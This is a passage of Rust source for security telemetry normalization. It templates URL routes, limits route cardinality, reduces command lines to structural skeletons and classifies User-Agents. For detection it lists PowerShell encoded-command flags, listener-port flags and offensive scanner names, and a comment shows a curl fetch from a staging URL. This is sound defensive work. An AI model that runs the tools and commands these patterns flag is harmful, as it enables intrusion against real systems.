        for pair in q.split('&') {
            if param_set.len() >= MAX_PARAM_NAMES_PER_URL {
                break;
            }
            let key = pair.split('=').next().unwrap_or("").trim();
            if !key.is_empty() && key.len() <= 64 {
                let clean_key: String = key
                    .chars()
                    .filter(|c| !c.is_control())
                    .map(|c| c.to_ascii_lowercase())
                    .collect();
                if !clean_key.is_empty() {
                    param_set.insert(clean_key);
                }
            }
        }
    }

    let mut template = String::with_capacity(raw_path.len().min(256) + 1);
    let mut discarded_ids = Vec::new();
    let mut segment_count = 0usize;
    const MAX_SEGMENTS: usize = 24;

    for raw_seg in raw_path.split('/') {
        let seg = raw_seg.trim();
        if seg.is_empty() {
            continue;
        }
        if segment_count >= MAX_SEGMENTS {
            template.push_str("/<TRUNC>");
            break;
        }
        segment_count += 1;
        template.push('/');

        if let Some(placeholder) = classify_route_segment(seg) {
            template.push_str(placeholder);
            if discarded_ids.len() < MAX_DISCARDED_IDS_PER_URL {
                discarded_ids.push(truncate_utf8(seg, MAX_DISCARDED_ID_BYTES).to_string());
            }
        } else {
            let clean_seg: String = truncate_utf8(seg, 64)
                .chars()
                .filter(|c| !c.is_control())
                .map(|c| c.to_ascii_lowercase())
                .collect();
            template.push_str(&clean_seg);
        }
    }

    if template.is_empty() {
        template.push('/');
    }

    RouteTemplateResult {
        template,
        discarded_ids,
        param_names: param_set.into_iter().collect(),
    }
}

fn classify_route_segment(seg: &str) -> Option<&'static str> {
    if is_uuid(seg) {
        return Some("<UUID>");
    }
    if is_iso_date_or_ts(seg) {
        return Some("<DATE>");
    }
    if seg.bytes().all(|b| b.is_ascii_digit()) {
        return Some("<INT>");
    }
    if is_hex_hash(seg, 8) {
        return Some("<HEX>");
    }
    if is_jwt_or_opaque_token(seg) {
        return Some("<TOK>");
    }
    None
}

fn is_uuid(s: &str) -> bool {
    let b = s.as_bytes();
    let b = if b.len() == 38 && b[0] == b'{' && b[37] == b'}' {
        &b[1..37]
    } else {
        b
    };
    if b.len() != 36 {
        return false;
    }
    for (i, &ch) in b.iter().enumerate() {
        if matches!(i, 8 | 13 | 18 | 23) {
            if ch != b'-' {
                return false;
            }
        } else if !ch.is_ascii_hexdigit() {
            return false;
        }
    }
    true
}

fn is_iso_date_or_ts(s: &str) -> bool {
    let b = s.as_bytes();
    if b.len() < 10 {
        return false;
    }
    let sep = b[4];
    if !matches!(sep, b'-' | b'.') || b[7] != sep {
        return false;
    }
    let digits_ok = b[0..4].iter().all(u8::is_ascii_digit)
        && b[5..7].iter().all(u8::is_ascii_digit)
        && b[8..10].iter().all(u8::is_ascii_digit);
    if !digits_ok {
        return false;
    }
    // Check plausible month (01..=12) and day (01..=31).
    let month = (b[5] - b'0') * 10 + (b[6] - b'0');
    let day = (b[8] - b'0') * 10 + (b[9] - b'0');
    if !(1..=12).contains(&month) || !(1..=31).contains(&day) {
        return false;
    }
    if b.len() == 10 {
        return true;
    }
    // Allow ISO-8601 datetime suffix (`T` or `_` followed by time digits).
    matches!(b[10], b'T' | b't' | b'_') && b.len() >= 16
}

fn is_hex_hash(s: &str, min_len: usize) -> bool {
    if s.len() < min_len {
        return false;
    }
    let b = s.as_bytes();
    if !b.iter().all(u8::is_ascii_hexdigit) {
        return false;
    }
    // Require at least one digit for 8..16 char strings so pure English words
    // spelled from a-f (e.g. "cascaded", "defaced") are not misclassified.
    s.len() >= 16 || b.iter().any(u8::is_ascii_digit)
}

fn is_jwt_or_opaque_token(s: &str) -> bool {
    // 1. JWT: `header.payload.signature` (three base64url parts).
    let mut dot_parts = s.split('.');
    if let (Some(h), Some(p), Some(sig), None) = (
        dot_parts.next(),
        dot_parts.next(),
        dot_parts.next(),
        dot_parts.next(),
    ) {
        let is_b64url = |part: &str| {
            part.len() >= 4
                && part
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'='))
        };
        if is_b64url(h) && is_b64url(p) && is_b64url(sig) && (h.starts_with("eyJ") || h.len() >= 12)
        {
            return true;
        }
    }

    // 2. Prefixed opaque IDs (e.g., `usr_01h9x8k2m3n4`, `ord_9f8a7b6c`, `sess_a1b2c3d4`).
    if let Some((prefix, rest)) = s.split_once('_') {
        if (2..=8).contains(&prefix.len())
            && prefix.bytes().all(|b| b.is_ascii_alphabetic())
            && rest.len() >= 8
            && rest.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-')
            && rest.bytes().any(|b| b.is_ascii_digit())
            && rest.bytes().any(|b| b.is_ascii_alphabetic())
        {
            return true;
        }
    }

    // 3. Base64 / base64url / high-entropy opaque token (`len >= 16`).
    if s.len() >= 16
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'+' | b'='))
    {
        let has_upper = s.bytes().any(|b| b.is_ascii_uppercase());
        let has_lower = s.bytes().any(|b| b.is_ascii_lowercase());
        let has_digit = s.bytes().any(|b| b.is_ascii_digit());
        let has_b64_pad_or_plus = s.ends_with('=') || s.contains('+');
        let classes = usize::from(has_upper) + usize::from(has_lower) + usize::from(has_digit);
        // Mixed-class base64/token OR explicit base64 padding/plus OR long digit-bearing token.
        if classes >= 3 || (has_b64_pad_or_plus && classes >= 2) {
            return true;
        }
        // Lowercase+digits with no word separator and >= 20 chars (e.g., ULID / ksuid / base32).
        if s.len() >= 20 && has_digit && (has_lower || has_upper) && !s.contains('-') && !s.contains('_') {
            return true;
        }
    }
    false
}

/// Hard ceiling on distinct hosts tracked by [`RouteCardinalityLimiter`] to
/// prevent unbounded host-map DoS from randomized `Host` headers.
pub const MAX_TRACKED_HOSTS: usize = 4096;

/// Bounded per-host route cardinality guard (`MAX_ROUTES_PER_HOST = 4096`,
/// `MAX_TRACKED_HOSTS = 4096`, + [`OVERFLOW_ROUTE`] bucket) preventing
/// scanner-induced ledger explosion and host-header cardinality DoS.
#[derive(Debug, Clone)]
pub struct RouteCardinalityLimiter {
    max_routes_per_host: usize,
    max_tracked_hosts: usize,
    hosts: HashMap<String, HashSet<String>>,
    overflow_hits: u64,
}

impl Default for RouteCardinalityLimiter {
    fn default() -> Self {
        Self::new(MAX_ROUTES_PER_HOST)
    }
}

impl RouteCardinalityLimiter {
    pub fn new(max_routes_per_host: usize) -> Self {
        Self::with_limits(MAX_TRACKED_HOSTS, max_routes_per_host)
    }

    pub fn with_limits(max_tracked_hosts: usize, max_routes_per_host: usize) -> Self {
        Self {
            max_routes_per_host: max_routes_per_host.max(1),
            max_tracked_hosts: max_tracked_hosts.max(1),
            hosts: HashMap::new(),
            overflow_hits: 0,
        }
    }

    /// Normalize `raw_url_or_path` and apply both the tracked-host ceiling and
    /// the per-host route cardinality cap. Returns the [`RouteTemplateResult`]
    /// with `template` rewritten to [`OVERFLOW_ROUTE`] on saturation.
    pub fn normalize_for_host(&mut self, host: &str, raw_url_or_path: &str) -> RouteTemplateResult {
        let mut res = route_template(raw_url_or_path);
        let host_key = host.trim().to_ascii_lowercase();
        if !self.hosts.contains_key(&host_key) && self.hosts.len() >= self.max_tracked_hosts {
            self.overflow_hits = self.overflow_hits.saturating_add(1);
            res.template = OVERFLOW_ROUTE.to_string();
            return res;
        }
        let routes = self.hosts.entry(host_key).or_default();
        if routes.contains(&res.template) {
            return res;
        }
        if routes.len() < self.max_routes_per_host {
            routes.insert(res.template.clone());
        } else {
            self.overflow_hits = self.overflow_hits.saturating_add(1);
            res.template = OVERFLOW_ROUTE.to_string();
        }
        res
    }

    pub fn tracked_host_count(&self) -> usize {
        self.hosts.len()
    }

    pub fn host_route_count(&self, host: &str) -> usize {
        self.hosts
            .get(&host.trim().to_ascii_lowercase())
            .map_or(0, HashSet::len)
    }

    pub fn is_host_saturated(&self, host: &str) -> bool {
        self.host_route_count(host) >= self.max_routes_per_host
    }

    pub fn overflow_hits(&self) -> u64 {
        self.overflow_hits
    }
}

// =============================================================================
// OCSFSKL1 Single-Pass Command-Line Structural Skeletonizer
// =============================================================================

/// Single-pass, zero-regex structural command-line skeletonizer (`OCSFSKL1`).
///
/// Normalizes volatile/high-cardinality tokens into low-NDV structural
/// placeholders while keeping executable names, flags, pipes, and shell
/// structure intact:
/// - Base64 payloads → `<B64:N+>` (coarse power-of-2 length bucket)
/// - IPv4 / IPv6 → `<PRIV_IP4>` / `<PUB_IP4>` / `<PRIV_IP6>` / `<PUB_IP6>`
/// - Ports (`:8080`, `-p 4444`, `--port=8443`) → `<PORT>`
/// - GUIDs/UUIDs → `<GUID>`
/// - Hex strings (`0x...` len >= 6 or bare hex len >= 16) → `<HEX>`
/// - Temp file paths (`/tmp/...`, `/var/tmp/...`, `/dev/shm/...`,
///   `C:\Windows\Temp\...`, `C:\Users\<user>\AppData\Local\Temp\...`) → `<TMP>`
/// - Timestamps (ISO-8601 / 10- or 13-digit epochs) → `<TS>`
/// - Large numeric literals → `<NUM>`
/// Collapse quoted temp paths containing whitespace (e.g.
/// `"C:\Users\Alice Smith\AppData\Local\Temp\x912.exe"`) BEFORE whitespace tokenization so
/// usernames with spaces do not split across tokens and leak volatile temp filenames.
fn collapse_quoted_temp_paths(input: &str) -> std::borrow::Cow<'_, str> {
    if !input.contains('"') && !input.contains('\'') {
        return std::borrow::Cow::Borrowed(input);
    }
    let bytes = input.as_bytes();
    let mut out: Option<String> = None;
    let mut last_copied = 0usize;
    let mut i = 0usize;
    while i < bytes.len() {
        let q = bytes[i];
        if q == b'"' || q == b'\'' {
            if let Some(rel_end) = input[i + 1..].find(q as char) {
                let end = i + 1 + rel_end;
                let inner = &input[i + 1..end];
                if inner.bytes().any(|b| b.is_ascii_whitespace()) {
                    if let Some(norm) = normalize_temp_path(inner) {
                        let buf = out.get_or_insert_with(|| String::with_capacity(input.len()));
                        buf.push_str(&input[last_copied..i]);
                        buf.push_str(&norm);
                        last_copied = end + 1;
                    }
                }
                i = end + 1;
                continue;
            }
        }
        i += 1;
    }
    match out {
        Some(mut buf) => {
            buf.push_str(&input[last_copied..]);
            std::borrow::Cow::Owned(buf)
        }
        None => std::borrow::Cow::Borrowed(input),
    }
}

pub fn skeletonize_cmdline(cmdline: &str) -> String {
    let trimmed = cmdline.trim();
    if trimmed.is_empty() {
        return String::new();
    }
    let preprocessed = collapse_quoted_temp_paths(trimmed);

    let mut out = String::with_capacity(preprocessed.len().min(MAX_CMDLINE_SKELETON_BYTES));
    let mut expect_b64 = false;
    let mut expect_port = false;
    let mut expect_cv = false;

    for raw_tok in preprocessed.split_whitespace() {
        if out.len() >= MAX_CMDLINE_SKELETON_BYTES {
            break;
        }

        // Strip enclosing quotes for inspection, keeping clean normalized token.
        let tok = raw_tok.trim_matches(|c| c == '"' || c == '\'');
        if tok.is_empty() {
            continue;
        }
        if !out.is_empty() {
            out.push(' ');
        }

        // Check for `--flag=value`, `-f=value`, or Windows `/processid:{GUID}` / `-flag:value`.
        if let Some((lhs, sep, rhs)) = split_flag_value(tok) {
            let lhs_lower = lhs.to_ascii_lowercase();
            let rhs_is_port = matches!(
                lhs_lower.as_str(),
                "--port" | "-port" | "-p" | "port" | "--lport" | "--rport" | "/port"
            );
            let rhs_is_b64 = is_encoded_flag(&lhs_lower);
            let rhs_is_cv = matches!(lhs_lower.as_str(), "/cv" | "-cv" | "--cv");
            push_bounded(&mut out, &lhs_lower);
            let mut sep_buf = [0u8; 4];
            push_bounded(&mut out, sep.encode_utf8(&mut sep_buf));
            if rhs_is_cv && is_windows_correlation_vector(rhs) {
                push_bounded(&mut out, "<CV>");
            } else if !rhs_is_port && is_ipc_handle_tuple(rhs) {
                push_bounded(&mut out, "<IPC_HANDLE>");
            } else {
                push_skeleton_token(&mut out, rhs, rhs_is_b64, rhs_is_port);
            }
            expect_b64 = false;
            expect_port = false;
            expect_cv = false;
            continue;
        }

        if expect_cv && is_windows_correlation_vector(tok) {
            push_bounded(&mut out, "<CV>");
        } else if !expect_port && is_ipc_handle_tuple(tok) {
            push_bounded(&mut out, "<IPC_HANDLE>");
        } else {
            push_skeleton_token(&mut out, tok, expect_b64, expect_port);
        }

        let lower_flag = tok.to_ascii_lowercase();
        expect_b64 = is_encoded_flag(&lower_flag);
        expect_port = matches!(lower_flag.as_str(), "-p" | "--port" | "-port" | "-lport" | "-rport");
        expect_cv = matches!(lower_flag.as_str(), "/cv" | "-cv" | "--cv");
    }

    out
}

fn push_bounded(out: &mut String, s: &str) {
    let remaining = MAX_CMDLINE_SKELETON_BYTES.saturating_sub(out.len());
    if remaining == 0 {
        return;
    }
    if s.len() <= remaining {
        out.push_str(s);
    } else {
        out.push_str(truncate_utf8(s, remaining));
    }
}

fn split_flag_value(tok: &str) -> Option<(&str, char, &str)> {
    // Support both `--flag=value` and Windows `/processid:{GUID}` / `-flag:value` forms while
    // never splitting drive paths (`C:\...`), URLs (`http://...`), or base64 padding (`==`).
    if !(tok.starts_with('-') || tok.starts_with('/')) {
        return None;
    }
    let sep_pos = tok.find(['=', ':'])?;
    if sep_pos == 0 || sep_pos + 1 >= tok.len() {
        return None;
    }
    let sep = tok.as_bytes()[sep_pos] as char;
    let lhs = &tok[..sep_pos];
    let rhs = &tok[sep_pos + 1..];
    if rhs.is_empty() || rhs == "=" || (sep == ':' && rhs.starts_with("//")) {
        return None;
    }
    let lhs_looks_flag = lhs.len() <= 48
        && lhs.len() >= 2
        && lhs
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'/' | b'.'));
    lhs_looks_flag.then_some((lhs, sep, rhs))
}

/// Match Chromium/Edge/Electron comma-separated IPC handle tuples such as
/// `4900,i,15368461780995133608,12373521340334241347,524288` or `1856,i,7300935`:
/// `>= 2` comma-separated non-empty segments where every segment is either ASCII digits
/// or a single ASCII letter (`i`, `r`, `w`, etc.) and at least one numeric segment has
/// `>= 4` digits.
fn is_ipc_handle_tuple(s: &str) -> bool {
    if !s.contains(',') {
        return false;
    }
    let mut seg_count = 0usize;
    let mut has_4plus_digit = false;
    for seg in s.split(',') {
        if seg.is_empty() {
            return false;
        }
        seg_count += 1;
        if seg.bytes().all(|b| b.is_ascii_digit()) {
            if seg.len() >= 4 {
                has_4plus_digit = true;
            }
        } else if seg.len() == 1 && seg.as_bytes()[0].is_ascii_alphabetic() {
            // Single-letter mode flag such as `i`, `r`, `w`.
        } else {
            return false;
        }
    }
    seg_count >= 2 && has_4plus_digit
}

fn is_encoded_flag(lower: &str) -> bool {
    matches!(
        lower,
        "-e" | "-ec"
            | "-enc"
            | "-enco"
            | "-encod"
            | "-encode"
            | "-encoded"
            | "-encodedcommand"
            | "/enc"
            | "/encodedcommand"
            | "--encodedcommand"
    )
}

fn push_skeleton_token(out: &mut String, tok: &str, expect_b64: bool, expect_port: bool) {
    // 1. Port following `-p` / `--port`.
    if expect_port && is_valid_port(tok) {
        push_bounded(out, "<PORT>");
        return;
    }

    // 2. GUID / UUID.
    if is_uuid(tok) {
        push_bounded(out, "<GUID>");
        return;
    }

    // 3. IPv4 or IPv4:port.
    if let Some(tag) = classify_ipv4_with_optional_port(tok) {
        push_bounded(out, tag);
        return;
    }

    // 4. IPv6 or [IPv6]:port.
    if let Some(tag) = classify_ipv6_with_optional_port(tok) {
        push_bounded(out, tag);
        return;
    }

    // 5. URL inside cmdline (e.g. `curl https://1.2.3.4:8443/v1/stage/99182`).
    if tok.starts_with("http://") || tok.starts_with("https://") {
        skeletonize_url_in_cmdline(out, tok);
        return;
    }

    // 6. Temp file paths (Linux / Windows).
    if let Some(norm) = normalize_temp_path(tok) {
        push_bounded(out, &norm);
        return;
    }

    // 7. Timestamps (ISO-8601 or 10/13-digit Unix epoch).
    if is_iso_date_or_ts(tok) || is_unix_epoch_ts(tok) {
        push_bounded(out, "<TS>");
        return;
    }

    // 8. Hex literals (`0x...` len >= 6 or bare hex len >= 16).
    if let Some(hex_body) = tok.strip_prefix("0x").or_else(|| tok.strip_prefix("0X")) {
        if hex_body.len() >= 6 && hex_body.bytes().all(|b| b.is_ascii_hexdigit()) {
            push_bounded(out, "<HEX>");
            return;
        }
    }
    if is_hex_hash(tok, 16) {
        push_bounded(out, "<HEX>");
        return;
    }

    // 9. Base64 blobs (`<B64:N+>`), including forwarder-truncated `...[truncated]` payloads.
    let b64_candidate = strip_truncated_b64_suffix(tok);
    if is_base64_blob(b64_candidate, expect_b64) {
        push_bounded(out, b64_bucket_tag(b64_candidate.len()));
        return;
    }

    // 10. Colon-prefixed port (`:8080`, `0.0.0.0:4444` already handled above).
    if let Some(port_part) = tok.strip_prefix(':') {
        if is_valid_port(port_part) {
            push_bounded(out, ":<PORT>");
            return;
        }
    }

    // 11. Multi-digit numeric literal (`>= 2` digits -> `<NUM>`).
    if tok.len() >= 2 && tok.bytes().all(|b| b.is_ascii_digit()) {
        push_bounded(out, "<NUM>");
        return;
    }

    // 12. Default: strip control chars, ASCII-lowercase, and collapse delimited 4+ digit suffixes.
    let clean: String = tok
        .chars()
        .filter(|c| !c.is_control())
        .map(|c| c.to_ascii_lowercase())
        .collect();
    let collapsed = collapse_delimited_volatile_nums(&clean);
    push_bounded(out, &collapsed);
}

fn collapse_delimited_volatile_nums(s: &str) -> String {
    const CONTAINER_HEX_PREFIXES: &[&str] = &[
        "pod",
        "ctr",
        "container",
        "build",
        "job",
        "task",
        "run",
        "tmp",
        "vol",
        "net",
    ];
    let bytes = s.as_bytes();
    let mut out = String::with_capacity(s.len());
    let mut i = 0usize;
    let mut last_copy = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'-' {
            let h_start = i + 1;
            // `get` (not slicing): the 36-byte window can end inside a multibyte character.
            if s.get(h_start..h_start + 36).is_some_and(is_uuid) {
                let u_end = h_start + 36;
                if u_end == bytes.len() || !bytes[u_end].is_ascii_alphanumeric() {
                    out.push_str(&s[last_copy..h_start]);
                    out.push_str("<GUID>");
                    last_copy = u_end;
                    i = u_end;
                    continue;
                }
            }
            let mut h_end = h_start;
            while h_end < bytes.len() && bytes[h_end].is_ascii_hexdigit() {
                h_end += 1;
            }
            let h_len = h_end - h_start;
            let right_bounded = h_end == bytes.len() || !bytes[h_end].is_ascii_alphanumeric();
            if h_len >= 8 && right_bounded {
                let seg = &bytes[h_start..h_end];
                let has_digit = seg.iter().any(u8::is_ascii_digit);
                let has_hex_alpha = seg.iter().any(|b| matches!(b, b'a'..=b'f'));
                let mut p_start = i;
                while p_start > 0
                    && !matches!(
                        bytes[p_start - 1],
                        b'/' | b'\\' | b':' | b'=' | b'_' | b'-' | b'.'
                    )
                {
                    p_start -= 1;
                }
                let prefix_label = &s[p_start..i];
                if (has_digit && has_hex_alpha) || CONTAINER_HEX_PREFIXES.contains(&prefix_label) {
                    out.push_str(&s[last_copy..h_start]);
                    out.push_str("<HEX>");
                    last_copy = h_end;
                    i = h_end;
                    continue;
                }
            }
        }
        if matches!(bytes[i], b':' | b'-' | b'_' | b'=' | b'/' | b'\\') {
            let d_start = i + 1;
            let mut d_end = d_start;
            while d_end < bytes.len() && bytes[d_end].is_ascii_digit() {
                d_end += 1;
            }
            if d_end - d_start >= 4 {
                out.push_str(&s[last_copy..d_start]);
                out.push_str("<NUM>");
                last_copy = d_end;
                i = d_end;
                continue;
            }
        } else if bytes[i].is_ascii_alphabetic() {
            let d_start = i + 1;
            let mut d_end = d_start;
            while d_end < bytes.len() && bytes[d_end].is_ascii_digit() {
                d_end += 1;
            }
            if d_end - d_start >= 5 {
                out.push_str(&s[last_copy..d_start]);
                out.push_str("<NUM>");
                last_copy = d_end;
                i = d_end;
                continue;
            }
        }
        i += 1;
    }
    if last_copy == 0 {
        return s.to_string();
    }
    out.push_str(&s[last_copy..]);
    out
}

fn is_valid_port(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 5
        && s.bytes().all(|b| b.is_ascii_digit())
        && s.parse::<u16>().is_ok_and(|p| p > 0)
}

fn parse_ipv4(s: &str) -> Option<[u8; 4]> {
    let mut octets = [0u8; 4];
    let mut count = 0usize;
    for part in s.split('.') {
        if count >= 4 || part.is_empty() || part.len() > 3 || !part.bytes().all(|b| b.is_ascii_digit()) {
            return None;
        }
        octets[count] = part.parse::<u8>().ok()?;
        count += 1;
    }
    (count == 4).then_some(octets)
}

fn is_private_ipv4(ip: [u8; 4]) -> bool {
    ip[0] == 10
        || ip[0] == 127
        || ip[0] == 0
        || (ip[0] == 172 && (16..=31).contains(&ip[1]))
        || (ip[0] == 192 && ip[1] == 168)
        || (ip[0] == 169 && ip[1] == 254)
        || (ip[0] == 100 && (64..=127).contains(&ip[1]))
}

fn classify_ipv4_with_optional_port(tok: &str) -> Option<&'static str> {
    if let Some((host, port)) = tok.rsplit_once(':') {
        if is_valid_port(port) {
            if let Some(ip) = parse_ipv4(host) {
                return Some(if is_private_ipv4(ip) {
                    "<PRIV_IP4>:<PORT>"
                } else {
                    "<PUB_IP4>:<PORT>"
                });
            }
        }
    }
    if let Some(ip) = parse_ipv4(tok) {
        return Some(if is_private_ipv4(ip) {
            "<PRIV_IP4>"
        } else {
            "<PUB_IP4>"
        });
    }
    None
}

fn classify_ipv6_with_optional_port(tok: &str) -> Option<&'static str> {
    if let Some(rest) = tok.strip_prefix('[') {
        if let Some((addr, after)) = rest.split_once(']') {
            let ip: std::net::Ipv6Addr = addr.parse().ok()?;
            let priv_v6 = is_private_ipv6(ip);
            if let Some(port) = after.strip_prefix(':') {
                if is_valid_port(port) {
                    return Some(if priv_v6 {
                        "<PRIV_IP6>:<PORT>"
                    } else {
                        "<PUB_IP6>:<PORT>"
                    });
                }
            }
            if after.is_empty() {
                return Some(if priv_v6 { "<PRIV_IP6>" } else { "<PUB_IP6>" });
            }
        }
        return None;
    }
    if tok.matches(':').count() >= 2 {
        let ip: std::net::Ipv6Addr = tok.parse().ok()?;
        return Some(if is_private_ipv6(ip) {
            "<PRIV_IP6>"
        } else {
            "<PUB_IP6>"
        });
    }
    None
}

fn is_private_ipv6(ip: std::net::Ipv6Addr) -> bool {
    let segs = ip.segments();
    ip.is_loopback()
        || ip.is_unspecified()
        || (segs[0] & 0xfe00) == 0xfc00 // fc00::/7 ULA
        || (segs[0] & 0xffc0) == 0xfe80 // fe80::/10 link-local
}

fn skeletonize_url_in_cmdline(out: &mut String, tok: &str) {
    let (scheme, rest) = match tok.split_once("://") {
        Some((s, r)) => (s.to_ascii_lowercase(), r),
        None => return,
    };
    let (authority, path_and_q) = match rest.find('/') {
        Some(pos) => (&rest[..pos], &rest[pos..]),
        None => (rest, "/"),
    };
    push_bounded(out, &scheme);
    push_bounded(out, "://");
    if let Some(ip_tag) = classify_ipv4_with_optional_port(authority)
        .or_else(|| classify_ipv6_with_optional_port(authority))
    {
        push_bounded(out, ip_tag);
    } else if let Some((host, port)) = authority.rsplit_once(':') {
        if is_valid_port(port) {
            push_bounded(out, &host.to_ascii_lowercase());
            push_bounded(out, ":<PORT>");
        } else {
            push_bounded(out, &authority.to_ascii_lowercase());
        }
    } else {
        push_bounded(out, &authority.to_ascii_lowercase());
    }
    let rt = route_template(path_and_q);
    push_bounded(out, &rt.template);
}

fn normalize_temp_path(tok: &str) -> Option<String> {
    let lower = tok.to_ascii_lowercase();
    for prefix in ["/tmp/", "/var/tmp/", "/dev/shm/"] {
        if lower.starts_with(prefix) && lower.len() > prefix.len() {
            return Some(format!("{prefix}<TMP>"));
        }
    }
    if let Some(idx) = lower.find("/.ansible/tmp/") {
        let prefix = &lower[..idx];
        let rest = &lower[idx + "/.ansible/tmp/".len()..];
        if !rest.is_empty() {
            return match rest.split_once('/') {
                Some((_, tail)) if !tail.is_empty() => {
                    Some(format!("{prefix}/.ansible/tmp/<TMP>/{tail}"))
                }
                _ => Some(format!("{prefix}/.ansible/tmp/<TMP>")),
            };
        }
    }
    if lower.starts_with(r"c:\windows\temp\") && lower.len() > r"c:\windows\temp\".len() {
        return Some(r"c:\windows\temp\<TMP>".to_string());
    }
    if lower.starts_with("c:/windows/temp/") && lower.len() > "c:/windows/temp/".len() {
        return Some(r"c:\windows\temp\<TMP>".to_string());
    }
    if lower.starts_with(r"c:\users\") || lower.starts_with("c:/users/") {
        let norm_bs = lower.replace('/', "\\");
        if let Some(idx) = norm_bs.find(r"\appdata\local\temp\") {
            if norm_bs.len() > idx + r"\appdata\local\temp\".len() {
                return Some(r"c:\users\<USER>\appdata\local\temp\<TMP>".to_string());
            }
        }
    }
    None
}

fn is_unix_epoch_ts(s: &str) -> bool {
    // 10-digit seconds (2001..2099: 1_000_000_000..4_102_444_800) or 13-digit millis.
    if s.len() == 10 && s.bytes().all(|b| b.is_ascii_digit()) {
        return s.parse::<u64>().is_ok_and(|v| (1_000_000_000..=4_102_444_800).contains(&v));
    }
    if s.len() == 13 && s.bytes().all(|b| b.is_ascii_digit()) {
        return s
            .parse::<u64>()
            .is_ok_and(|v| (1_000_000_000_000..=4_102_444_800_000).contains(&v));
    }
    false
}

fn strip_truncated_b64_suffix(s: &str) -> &str {
    let trimmed = s
        .strip_suffix("...[truncated]")
        .or_else(|| s.strip_suffix("...[TRUNCATED]"))
        .or_else(|| s.strip_suffix("[truncated]"))
        .or_else(|| s.strip_suffix("..."));
    trimmed.unwrap_or(s)
}

/// Match Windows Correlation Vector tokens (`<14..=32 base64 chars>.<int>[.<int>...]`), e.g.
/// `sihclient.exe /cv 0nzWNXnftk+99vM5+67ipw.0.1` or `upfc.exe /cv v7r5LVsvL0C8GZqq2Uy0wQ.0`.
fn is_windows_correlation_vector(s: &str) -> bool {
    let Some((base, rest)) = s.split_once('.') else {
        return false;
    };
    if !(14..=32).contains(&base.len())
        || !base
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=' | b'-' | b'_'))
    {
        return false;
    }
    let mut segs = 0usize;
    for part in rest.split('.') {
        if part.is_empty() || part.len() > 6 || !part.bytes().all(|b| b.is_ascii_digit()) {
            return false;
        }
        segs += 1;
    }
    (1..=8).contains(&segs)
}

fn is_base64_blob(s: &str, expect_b64: bool) -> bool {
    let min_len = if expect_b64 { 16 } else { 24 };
    if s.len() < min_len {
        return false;
    }
    // Exclude filesystem paths and flags.
    if s.starts_with('-') || s.contains('\\') || s.contains(':') {
        return false;
    }
    // Allow base64 (`/`, `+`, `=`) or base64url (`-`, `_`, `=`), but reject obvious Unix paths
    // with multiple slashes and lowercase words (e.g., `/usr/local/bin/python3`).
    if s.starts_with('/') {
        return false;
    }
    let valid_chars = s
        .bytes()
        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=' | b'-' | b'_'));
    if !valid_chars {
        return false;
    }
    if expect_b64 {
        return true;
    }
    let has_upper = s.bytes().any(|b| b.is_ascii_uppercase());
    let has_lower = s.bytes().any(|b| b.is_ascii_lowercase());
    let has_digit = s.bytes().any(|b| b.is_ascii_digit());
    let has_pad_or_plus = s.ends_with('=') || s.contains('+');
    let slash_count = s.bytes().filter(|&b| b == b'/').count();
    // Avoid classifying long hyphen/underscore identifiers like `my_long_config_variable_name`.
    if !has_upper && !has_digit && !has_pad_or_plus {
        return false;
    }
    if slash_count > 0 && !has_upper && !has_pad_or_plus {
        return false;
    }
    (has_upper && has_lower && has_digit)
        || (has_pad_or_plus && (has_upper || has_lower))
        || (s.len() >= 40 && has_upper && has_lower && !s.contains('-'))
}

fn b64_bucket_tag(len: usize) -> &'static str {
    if len >= 1024 {
        "<B64:1024+>"
    } else if len >= 512 {
        "<B64:512+>"
    } else if len >= 256 {
        "<B64:256+>"
    } else if len >= 128 {
        "<B64:128+>"
    } else if len >= 64 {
        "<B64:64+>"
    } else if len >= 32 {
        "<B64:32+>"
    } else {
        "<B64:16+>"
    }
}

// =============================================================================
// User-Agent Family Classifier
// =============================================================================

/// Deterministically classify a raw HTTP `User-Agent` into a stable family
/// label (`scanner:*`, `sdk:*`, `script:*`, `cli:*`, `bot:*`, `browser:*`,
/// `unknown`, or `other`).
///
/// Scanners and automation libraries are matched BEFORE generic browser tokens
/// so spoofed Mozilla-prefixed scanner UAs cannot masquerade as browsers.
pub fn ua_family(user_agent: &str) -> &'static str {
    let trimmed = user_agent.trim();
    if trimmed.is_empty() {
        return "unknown";
    }
    let lower = trimmed.to_ascii_lowercase();
    if is_placeholder(&lower) {
        return "unknown";
    }

    // 1. Offensive scanners & recon tools (check first — many include Mozilla/5.0).
    if lower.contains("nuclei") {
        return "scanner:nuclei";
    }
    if lower.contains("sqlmap") {
        return "scanner:sqlmap";
    }
    if lower.contains("nikto") {
        return "scanner:nikto";
    }
    if lower.contains("nmap") {
        return "scanner:nmap";
    }
    if lower.contains("masscan") {
        return "scanner:masscan";
    }
    if lower.contains("zgrab") {
        return "scanner:zgrab";
    }
    if lower.contains("ffuf") || lower.contains("fuzz faster u fool") {
        return "scanner:ffuf";
    }
    if lower.contains("gobuster") {
        return "scanner:gobuster";
    }
    if lower.contains("feroxbuster") {
        return "scanner:feroxbuster";
    }
    if lower.contains("wpscan") {
        return "scanner:wpscan";
    }
    if lower.contains("burp") {
        return "scanner:burp";
    }
    if lower.contains("nessus") {
        return "scanner:nessus";
    }
    if lower.contains("qualys") {
        return "scanner:qualys";
    }
    if lower.contains("censys") {
        return "scanner:censys";
    }
    if lower.contains("shodan") {
        return "scanner:shodan";
    }
    if lower.contains("acunetix") {
        return "scanner:acunetix";
    }
    if lower.contains("hydra") {
        return "scanner:hydra";
    }

    // 2. Cloud & infrastructure SDKs.
    if lower.contains("boto3")
        || lower.contains("botocore")
        || lower.contains("aws-cli")
        || lower.contains("aws-sdk")
    {
        return "sdk:boto3";
    }
    if lower.contains("azure-sdk") || lower.contains("azsdk-") || lower.contains("azurecli") {
        return "sdk:azure-sdk";
    }
    if lower.contains("google-cloud-sdk")
        || lower.contains("gcloud/")
        || lower.contains("google-api-")
    {
        return "sdk:google-cloud";
    }
